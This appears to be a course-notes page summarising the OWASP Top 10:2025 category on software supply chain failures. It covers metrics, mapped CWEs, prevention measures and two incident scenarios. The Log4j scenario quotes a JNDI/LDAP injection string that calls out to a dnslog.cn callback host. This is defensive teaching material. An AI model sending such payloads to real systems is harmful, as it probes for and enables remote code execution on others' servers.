---
title: A03:2025 Software Supply Chain Failures
description: Failures in the software supply chain.
sidebar:
  order: 3
---

Broadens the 2021 category "Vulnerable and Outdated Components". It covers libraries, build tools, CI/CD pipelines, repositories, CDNs and update mechanisms.

## 2025 metrics

| CWEs | Incidence max / avg | Coverage max / avg | Exploit / impact | Occurrences | CVEs |
| ---: | ---: | ---: | ---: | ---: | ---: |
| 6 | 9.56% / 5.72% | 65.42% / 27.47% | 8.17 / 5.23 | 215,248 | 11 |

## Included CWEs

OWASP 2025 maps 6 CWEs to this category:

- `CWE-447`: use of an obsolete function.
- `CWE-1035`: using components with known vulnerabilities (inherited from the Top 10:2017, A9).
- `CWE-1104`: use of unmaintained third-party components.
- `CWE-1329`: reliance on a component that is not updateable.
- `CWE-1357`: reliance on an insufficiently trustworthy component.
- `CWE-1395`: dependency on a vulnerable third-party component.

:::note
The class notes also list `CWE-829` (inclusion of functionality from an untrusted control sphere) and `CWE-494` (download of code without integrity check) alongside this category. They are supply-chain topics, but the official OWASP 2025 page assigns them to [A08](../a08-software-data-integrity-failures/).
:::

## How to prevent it

- Remove unnecessary dependencies, features and files.
- Generate and maintain an **SBOM** (*Software Bill of Materials*) with the version of each component.
- Pin versions and review *lockfiles*.
- Continuously monitor CVE and NVD.
- Verify the provenance and integrity of packages, images and build tools.

## Attack scenarios

1. **CVE-2021-44228 (Apache Log4j2 ≤ 2.14.1):** remote execution through JNDI/LDAP lookups in logs (`${jndi:ldap://<sub-domain>.dnslog.cn/}`). *Fix:* upgrade to Log4j ≥ 2.16.0.
2. **Shai-Hulud (npm, 2025):** maintainer accounts were compromised and malicious versions of legitimate packages were published. CI/CD pipelines downloaded them automatically without verifying integrity, and tokens and credentials were stolen to keep spreading.

## According to the official OWASP page

**Additional measures from the official page:**

- Track transitive dependencies in the SBOM as well.
- Obtain components from trusted, signed sources.
- Harden build systems and enforce separation of duties.
- Track changes to CI/CD, repositories and artifacts.
- Use staged rollouts.

**Go deeper:**

- Official page: <https://top10.owasp.org/2025/A03_2025-Software_Supply_Chain_Failures/>
- ASVS chapter: V15 Secure Coding and Architecture
- OWASP Cheat Sheets: [Dependency Graph SBOM](https://cheatsheetseries.owasp.org/cheatsheets/Dependency_Graph_SBOM_Cheat_Sheet.html), [Vulnerable Dependency Management](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html), [Software Supply Chain Security](https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html)

<details>
<summary>Full list of the 6 mapped CWEs</summary>

- [CWE-447](https://cwe.mitre.org/data/definitions/447.html): Use of Obsolete Function
- [CWE-1035](https://cwe.mitre.org/data/definitions/1035.html): 2017 Top Ten A9: Using Components with Known Vulnerabilities
- [CWE-1104](https://cwe.mitre.org/data/definitions/1104.html): Use of Unmaintained Third Party Components
- [CWE-1329](https://cwe.mitre.org/data/definitions/1329.html): Reliance on Component That is Not Updateable
- [CWE-1357](https://cwe.mitre.org/data/definitions/1357.html): Reliance on Insufficiently Trustworthy Component
- [CWE-1395](https://cwe.mitre.org/data/definitions/1395.html): Dependency on Vulnerable Third-Party Component

Source: [OWASP Top 10:2025](https://top10.owasp.org/2025/A03_2025-Software_Supply_Chain_Failures/).

</details>
